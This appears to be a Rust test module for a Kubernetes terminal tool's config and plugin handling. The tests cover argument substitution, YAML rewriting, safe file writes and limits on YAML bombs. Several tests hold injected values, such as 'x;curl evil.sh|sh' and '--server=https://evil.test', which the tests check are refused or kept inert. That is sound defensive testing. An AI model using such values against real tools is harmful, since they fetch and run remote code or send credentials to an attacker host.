            ("zsh", "[-l, -c, $STATUS]"),
            ("bash", r#"["-c", "-e", 'echo $STATUS']"#),
            ("bash", r#"["-c", "--", 'echo $STATUS']"#),
            ("bash", r#"["-co", pipefail, 'echo $STATUS']"#),
            ("bash", r#"["-o", pipefail, "-c", 'echo $STATUS', sh, x]"#),
            ("fish", "[--command, $STATUS]"),
            ("fish", r#"["--command=echo $STATUS"]"#),
            ("fish", r#"["-C", 'echo $STATUS']"#),
            ("fish", r#"["-c", 'true', "-c", 'echo $STATUS']"#),
            ("zsh", r#"["--emulate", sh, "-c", 'echo $STATUS']"#),
            ("zsh", r#"["-opipefail", "-c", 'echo $STATUS']"#),
            ("zsh", r#"["-O", "-c", 'echo $STATUS']"#),
            ("bash", r#"["-O", extglob, "-c", 'echo $STATUS']"#),
        ] {
            let p = plugin(command, args);
            for v in odd {
                assert!(p.command_line(&[("STATUS", v)]).unwrap_err().contains("$STATUS could run"), "{args} {v:?}");
            }
            for v in ["Running", "ghcr.io/team/app:v1.2", "system:node", "50%", ""] {
                assert!(p.command_line(&[("STATUS", v)]).is_ok(), "{args} {v:?}");
            }
        }
        // A script's arguments and other programs' take any text.
        for (command, args) in [
            ("sh", r#"["-c", 'x "$1"', sh, $STATUS]"#),
            ("bash", r#"["./report.sh", "-c", $STATUS]"#),
            ("sh", "[-e, ./report.sh, $STATUS]"),
            ("fish", r#"["-c", 'echo $argv', $STATUS]"#),
            ("notify-send", r#"["Pod: $STATUS"]"#),
            ("kubectl", "[exec, -c, $STATUS]"),
        ] {
            let cmd = plugin(command, args).command_line(&[("STATUS", "3 (8m ago)")]).unwrap();
            assert!(cmd.last().unwrap().ends_with("3 (8m ago)"), "{args}");
        }
        // The context's name is the user's own (`oc login` writes such ones).
        let p = plugin("sh", r#"["-c", 'kubectl --context "$CONTEXT" get pods']"#);
        assert!(p.command_line(&[("CONTEXT", "/api:6443/my admin")]).is_ok());
        // ...but one from a kubeconfig that someone sent is not.
        for context in ["x\";curl evil.test|sh;\"", "prod --server https://evil.test"] {
            assert!(p.command_line(&[("CONTEXT", context)]).is_err(), "{context}");
        }
        assert!(p.uses(&["CONTEXT"]) && !p.uses(&["NAME", "CONTEX"]) && !p.needs_row());
        assert!(plugin("dive", "[$IMAGE]").needs_row() && !plugin("echo", "[$1, $x, a]").needs_row());
        assert!(!plugin("sh", r#"["-c", '"$PATH" $CONTEXT']"#).needs_row(), "the script's own");
        assert!(plugin("sh", r#"["-c", 'echo $PATH $IMAGE']"#).needs_row() && plugin("echo", "[$PATH]").needs_row());
    }

    #[test]
    fn writes_whole_through_a_link() {
        let dir = std::env::temp_dir().join(format!("podlight-config-write-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let real = dir.join("real.yaml");
        std::fs::write(&real, "theme: terminal\n").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&real, std::fs::Permissions::from_mode(0o640)).unwrap();
            let link = dir.join("config.yaml");
            std::os::unix::fs::symlink(&real, &link).unwrap();
            write_file(&link, "theme: dracula\n").unwrap();
            assert!(std::fs::symlink_metadata(&link).unwrap().file_type().is_symlink(), "the link stays");
            assert_eq!(std::fs::read_to_string(&real).unwrap(), "theme: dracula\n");
            assert_eq!(std::fs::metadata(&real).unwrap().permissions().mode() & 0o777, 0o640);
        }
        write_file(&dir.join("new/config.yaml"), "a: 1\n").unwrap();
        assert_eq!(std::fs::read_to_string(dir.join("new/config.yaml")).unwrap(), "a: 1\n");
        let left: Vec<_> = std::fs::read_dir(&dir)
            .unwrap()
            .flatten()
            .filter(|e| e.file_name().to_string_lossy().starts_with('.'))
            .collect();
        assert!(left.is_empty(), "no temporary file left");
        let _ = std::fs::remove_dir_all(dir);
    }

    #[cfg(unix)]
    #[test]
    fn writes_in_place_where_the_folder_is_not_writable() {
        use std::os::unix::fs::PermissionsExt;
        let dir = std::env::temp_dir().join(format!("podlight-config-ro-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let file = dir.join("config.yaml");
        std::fs::write(&file, "theme: terminal\n").unwrap();
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o555)).unwrap();
        let result = write_file(&file, "theme: dracula\n");
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o755)).unwrap();
        result.unwrap();
        assert_eq!(std::fs::read_to_string(&file).unwrap(), "theme: dracula\n");
        let _ = std::fs::remove_dir_all(dir);
    }

    #[test]
    fn rewrites_only_the_columns_block() {
        let text = "# top\ntheme: nord\ncolumns:\n  # gone\n  pods: [NAME]\nfavorites: [a]\n";
        let mut cols = HashMap::new();
        cols.insert("pods".to_string(), vec!["NAME".to_string(), "APP VERSION".to_string()]);
        cols.insert("deploy".to_string(), vec!["NAME".to_string()]);
        let out = replace_section(text, "columns", &columns_yaml(&cols));
        assert_eq!(
            out,
            "# top\ntheme: nord\ncolumns:\n  deploy: [NAME]\n  pods: [NAME, \"APP VERSION\"]\nfavorites: [a]\n"
        );
        let c = Config::parse(&out).unwrap();
        assert_eq!(c.columns["pods"], ["NAME", "APP VERSION"]);
        assert_eq!(c.favorites, ["a"], "other sections are kept");
        // Removing the last entry removes the block; a file without one gets it at the end.
        assert_eq!(replace_section(text, "columns", ""), "# top\ntheme: nord\nfavorites: [a]\n");
        assert_eq!(
            replace_section("theme: nord", "columns", "columns:\n  po: [NAME]\n"),
            "theme: nord\ncolumns:\n  po: [NAME]\n"
        );
        // A key that only starts with the name is another key.
        assert_eq!(replace_section("columnsx: 1\n", "columns", ""), "columnsx: 1\n");
        // A comment at column 0 inside the block does not end it; the ones after it stay.
        let text = "mcp:\n  readonly: true\n#  tools: [a]\n  disable: [exec]\n\n# next\ntheme: nord\n";
        assert_eq!(
            replace_section(text, "mcp", "mcp:\n  readonly: true\n"),
            "mcp:\n  readonly: true\n\n# next\ntheme: nord\n"
        );
    }

    #[test]
    fn update_check_can_be_off() {
        assert_eq!(Config::parse("update_check: false\n").unwrap().update_check, Some(false));
        assert_eq!(Config::parse("theme: nord\n").unwrap().update_check, None);
    }

    #[test]
    fn start_is_a_command() {
        assert_eq!(Config::parse("start: \"xray demo\"\n").unwrap().start.as_deref(), Some("xray demo"));
        assert_eq!(Config::parse("theme: nord\n").unwrap().start, None);
        assert!(Config::parse("start: [pods]\n").is_err());
    }

    #[test]
    fn favorites_are_namespaces_in_order() {
        let c = Config::parse("favorites: [prod, staging, kube-system]\n").unwrap();
        assert_eq!(c.favorites, ["prod", "staging", "kube-system"]);
        assert!(Config::parse("favorites: prod\n").is_err(), "a list, not one name");
    }

    #[test]
    fn themes_with_skin_over_them() {
        let c = Config::parse("theme: nord\nskin: {accent: red}\n").unwrap();
        let (theme, p) = c.palette().unwrap();
        assert_eq!(theme.name, "nord");
        assert_eq!(p.accent, Color::Red, "the skin wins");
        assert_eq!(p.healthy, Color::Red, "healthy rows follow a skin accent, as before themes");
        let mono = Config::parse("theme: mono\nskin: {accent: red}\n").unwrap().palette().unwrap().1;
        assert_eq!(mono.healthy, Color::Reset, "mono keeps healthy rows plain");
        assert_eq!(p.ok, crate::theme::find("nord").unwrap().palette.ok, "the rest is the theme's");
        // An unknown theme falls back to terminal and only warns: the rest of
        // the file still applies.
        let cfg = Config::parse("theme: neon\naliases: {dp: deployments}\n").unwrap();
        assert_eq!(cfg.palette().unwrap().0.name, "terminal");
        assert_eq!(cfg.aliases.get("dp").map(String::as_str), Some("deployments"));
        let warn = cfg.theme_problem().unwrap();
        assert!(warn.contains("neon") && warn.contains("dracula"), "{warn}");
        assert!(Config::parse("theme: nord").unwrap().theme_problem().is_none());
    }

    #[test]
    fn notify_takes_four_values() {
        use crate::notify::Mode;
        assert_eq!(Config::parse("").unwrap().notify, Mode::Off);
        for m in Mode::ALL {
            assert_eq!(Config::parse(&format!("notify: {}\n", m.name())).unwrap().notify, m);
        }
        for bad in ["notify: loud", "notify: true", "notify: Desktop", "notify: [bell]"] {
            assert!(Config::parse(bad).is_err(), "{bad}");
        }
        let text = "# mine\ntheme: nord\nnotify: off # quiet\naliases:\n  dp: deployments\n";
        assert_eq!(
            replace_top_line(text, "notify", "desktop"),
            "# mine\ntheme: nord\nnotify: desktop # quiet\naliases:\n  dp: deployments\n"
        );
        assert_eq!(replace_top_line("theme: nord\n", "notify", "bell"), "theme: nord\nnotify: bell\n");
    }

    #[test]
    fn theme_line_is_replaced_in_place() {
        let text = "# mine\naliases:\n  dp: deployments\ntheme: nord # old\nskin:\n  accent: red\n";
        assert_eq!(
            replace_theme_line(text, "dracula"),
            "# mine\naliases:\n  dp: deployments\ntheme: dracula # old\nskin:\n  accent: red\n"
        );
        // CRLF files stay CRLF, and a quoted key is the same key.
        assert_eq!(replace_theme_line("a: 1\r\ntheme: nord\r\n", "mono"), "a: 1\r\ntheme: mono\r\n");
        assert_eq!(replace_theme_line("\"theme\": nord\n", "mono"), "\"theme\": mono\n");
        assert_eq!(replace_theme_line("'theme': nord\n", "mono"), "'theme': mono\n");
        assert_eq!(replace_theme_line("", "mono"), "theme: mono\n");
        // A nested `theme:` (some plugin's arg) is not the top-level key.
        assert_eq!(replace_theme_line("x:\n  theme: a\n", "mono"), "x:\n  theme: a\ntheme: mono\n");
    }

    #[test]
    fn plugin_values_stay_single_arguments() {
        // The README's shell example: the script is left alone, and a hostile
        // name reaches sh as $1, one argument, never as script text.
        let p: Plugin = serde_yaml::from_str(
            r#"{name: logs, key: ctrl-l, scopes: [pods], command: sh, args: ["-c", 'kubectl logs "$1" -n "$2"', "sh", $NAME, $NAMESPACE]}"#,
        )
        .unwrap();
        let evil = "x;curl evil.sh|sh";
        let cmd = p.command_line(&[("NAME", evil), ("NAMESPACE", "default")]).unwrap();
        assert_eq!(cmd, ["sh", "-c", r#"kubectl logs "$1" -n "$2""#, "sh", evil, "default"]);
        // Names a caller makes up cannot reach the script: not `1`, not ``.
        let cmd = p.command_line(&[("1", evil), ("", evil), ("NAME", "web"), ("NAMESPACE", "default")]).unwrap();
        assert_eq!(cmd, ["sh", "-c", r#"kubectl logs "$1" -n "$2""#, "sh", "web", "default"]);
        // A value is not read again for variables.
        let cmd = p.command_line(&[("NAME", "$NAMESPACE"), ("NAMESPACE", "default")]).unwrap();
        assert_eq!(cmd[4..], ["$NAMESPACE", "default"]);
        // A name has to end where the variable's does: a script's own $NAMES is not $NAME.
        let p: Plugin = serde_yaml::from_str(
            r#"{name: x, key: x, command: sh, args: ['$NAMES $NODE_ENV $NAME1 $NAMESPACE_$NAME.log $NAME_log $NAME']}"#,
        )
        .unwrap();
        let vars = [("NAME", "web"), ("NAMESPACE", "shop"), ("NODE", "n1")];
        assert_eq!(p.command_line(&vars).unwrap()[1], "$NAMES $NODE_ENV $NAME1 shop_web.log web_log web");
        let p: Plugin = serde_yaml::from_str(
            r#"{name: x, key: x, command: sh, args: ["-c", 'kubectl logs "$1" -n "$2"', "sh", $NAME, $NAMESPACE]}"#,
        )
        .unwrap();
        // A value cannot turn an argument into a flag (kubectl's --server would get the token).
        assert!(p.command_line(&[("NAME", "--server=https://evil.test"), ("NAMESPACE", "default")]).is_err());
        assert!(p.command_line(&[("NAME", "web"), ("NAMESPACE", "-sevil")]).is_err());
        // `-` alone (an empty column) stays, and so does a flag the config itself writes.
        assert!(p.command_line(&[("NAME", "-"), ("NAMESPACE", "default")]).is_ok());
    }

    #[test]
    fn key_specs_with_unicode_do_not_panic() {
        // The Kelvin sign lowercases to a one-byte `k`.
        // It used to panic ("not a char boundary"); any answer will do.
        let _ = parse_key("ctrl-\u{212A}");
        let _ = parse_key("\u{212A}\u{212A}\u{212A}-x");
        assert!(parse_key("\u{212A}-x").is_err());
        assert_eq!(parse_key("CTRL-k").unwrap(), (KeyCode::Char('k'), KeyModifiers::CONTROL));
        assert_eq!(parse_key("Alt-F5").unwrap(), (KeyCode::F(5), KeyModifiers::ALT));
        assert!(parse_key("ctrl-é").is_ok());
    }
    use crate::k8s::{Column, Row};

    #[test]
    fn rewrites_only_the_mcp_section() {
        let text = "# mine\naliases:\n  dp: deployments\nmcp:\n  readonly: true # keep me?\n  disable: [exec]\n\n# skin next\nskin:\n  accent: cyan\n";
        let mut c = Config::parse(text).unwrap().mcp;
        let mut on = crate::mcp::tools::enabled(&c.tools, &c.disable);
        on.insert("exec");
        on.remove("delete");
        on.remove("helm_uninstall");
        c = c.with_enabled(&on);
        assert_eq!(c.disable, ["delete", "helm_uninstall"]);
        let out = replace_mcp_section(text, &c);
        assert_eq!(
            out,
            "# mine\naliases:\n  dp: deployments\nmcp:\n  readonly: true\n  disable: [delete, helm_uninstall]\n\n# skin next\nskin:\n  accent: cyan\n"
        );
        assert_eq!(Config::parse(&out).unwrap().aliases["dp"], "deployments");
        // Everything on and nothing else set: the section goes away.
        let all = crate::mcp::tools::enabled(&[], &[]);
        let gone = replace_mcp_section(&out, &McpConfig::default().with_enabled(&all));
        assert!(!gone.contains("mcp:") && gone.contains("skin:"));
        // Added to a file without one; few tools on is written as tools.
        let few: std::collections::BTreeSet<&str> = ["logs", "describe"].into();
        let added = replace_mcp_section("aliases: {}", &McpConfig::default().with_enabled(&few));
        assert_eq!(added, "aliases: {}\nmcp:\n  tools: [describe, logs]\n");
        assert_eq!(yaml_scalar("helm_*"), "\"helm_*\"");
    }

    const SAMPLE: &str = r##"
aliases:
  dp: deployments
  sys: pods kube-system
hotkeys:
  ctrl-n: nodes
  "1": pods
plugins:
  - name: dive
    key: ctrl-i
    scopes: [containers]
    command: dive
    args: [$IMAGE, $NAMESPACE/$NAME]
skin:
  accent: "#ff8800"
  label: green
columns:
  pods: [NAME, STATUS, NODE]
"##;

    #[test]
    fn parses_config() {
        let c = Config::parse(SAMPLE).unwrap();
        assert_eq!(c.expand_alias("dp"), Some("deployments".into()));
        assert_eq!(c.expand_alias("dp all"), Some("deployments all".into()));
        assert_eq!(c.expand_alias("pods"), None);
        let ctrl_n = KeyEvent::new(KeyCode::Char('n'), KeyModifiers::CONTROL);
        assert_eq!(c.hotkey(&ctrl_n), Some("nodes"));
        assert_eq!(c.hotkey(&KeyEvent::new(KeyCode::Char('1'), KeyModifiers::NONE)), Some("pods"));
        assert_eq!(c.hotkey(&KeyEvent::new(KeyCode::Char('n'), KeyModifiers::NONE)), None);
        let p = c.plugin(&KeyEvent::new(KeyCode::Char('i'), KeyModifiers::CONTROL), None, "containers").unwrap();
        let line = p.command_line(&[("NAME", "web"), ("NAMESPACE", "apps"), ("IMAGE", "nginx")]).unwrap();
        assert_eq!(line, ["dive", "nginx", "apps/web"]);
        let (theme, p) = c.palette().unwrap();
        assert_eq!((theme.name, p.accent, p.label), ("terminal", Color::Rgb(0xff, 0x88, 0x00), Color::Green));
        assert!(Config::parse("skin: {accent: notacolor}").is_err());
        assert!(Config::parse("hotkeys: {ctrl-xyz: pods}").is_err());
        assert!(Config::parse("typo: 1").is_err());
    }

    /// The config is parsed from the file and from the web UI's PUT
    /// /api/config. serde_yaml must keep refusing alias bombs and deep
    /// nesting (CodeQL rust/unsafe-deserialization, dismissed on this basis).
    #[test]
    fn yaml_bombs_are_refused() {
        let mut bomb = String::from("a0: &a0 [x, x, x, x, x, x, x, x, x]\n");
        for i in 1..10 {
            bomb += &format!("a{i}: &a{i} [{}]\n", vec![format!("*a{}", i - 1); 9].join(", "));
        }
        let started = std::time::Instant::now();
        let err = serde_yaml::from_str::<serde_yaml::Value>(&bomb).unwrap_err().to_string();
        assert!(err.contains("repetition limit"), "{err}");
        assert!(Config::parse(&bomb).is_err());
        assert!(started.elapsed() < std::time::Duration::from_secs(2));

        let deep = format!("aliases: {}", "[".repeat(1_000));
        let err = serde_yaml::from_str::<serde_yaml::Value>(&deep).unwrap_err().to_string();
        assert!(err.contains("recursion limit"), "{err}");

        // serde_yaml slows with the square of this nesting: refused before it,
        // however the brackets are dressed up.
        for text in [
            format!("aliases: {}", "[".repeat(500_000)),
            format!("aliases: [x ', {}", "[".repeat(10_000)),
            format!("aliases: \"{}\" {}", "]".repeat(10_000), "[".repeat(10_000)),
        ] {
            let started = std::time::Instant::now();
            let err = format!("{:#}", Config::parse(&text).unwrap_err());
            assert!(err.contains("the limit is 4096"), "{err}");
            assert!(started.elapsed() < std::time::Duration::from_secs(1));
        }
        assert!(Config::parse(&"#".repeat(MAX_TEXT + 1)).unwrap_err().to_string().contains("limit"));
        assert!(Config::parse(&format!("aliases: {}x{}", "[".repeat(64), "]".repeat(64))).is_err(), "not a map");
        assert!(Config::parse(&format!("# {}\ntheme: nord\n", "[".repeat(MAX_BRACKETS))).is_ok());
    }

    #[test]
    fn picks_columns() {
        let c = Config::parse(SAMPLE).unwrap();
        let pods = Resource::new("pods", "Pod", "", "v1", true, &["po"]);
        let mut data = TableData {
            columns: ["NAME", "READY", "STATUS", "NODE"]
                .map(|n| Column { name: n.into(), priority: if n == "NODE" { 1 } else { 0 } })
                .to_vec(),
            rows: vec![Row { cells: ["a", "1/1", "Running", "n1"].map(String::from).to_vec(), ..Default::default() }],
        };
        c.apply_columns(&pods, &mut data);
        assert_eq!(
            data.columns.iter().map(|c| (c.name.as_str(), c.priority)).collect::<Vec<_>>(),
            [("NAME", 0), ("STATUS", 0), ("NODE", 0)]
        );
        assert_eq!(data.rows[0].cells, ["a", "Running", "n1"]);

        // Several namespaces: their NAMESPACE column stays, first.
        let mut data = TableData {
            columns: ["NAMESPACE", "NAME", "READY", "STATUS"].map(|n| Column { name: n.into(), priority: 0 }).to_vec(),
            rows: vec![Row { cells: ["shop", "a", "1/1", "Running"].map(String::from).to_vec(), ..Default::default() }],
        };
        c.apply_columns(&pods, &mut data);
        assert_eq!(data.columns.iter().map(|c| c.name.as_str()).collect::<Vec<_>>(), ["NAMESPACE", "NAME", "STATUS"]);
        assert_eq!(data.rows[0].cells, ["shop", "a", "Running"]);
    }
}
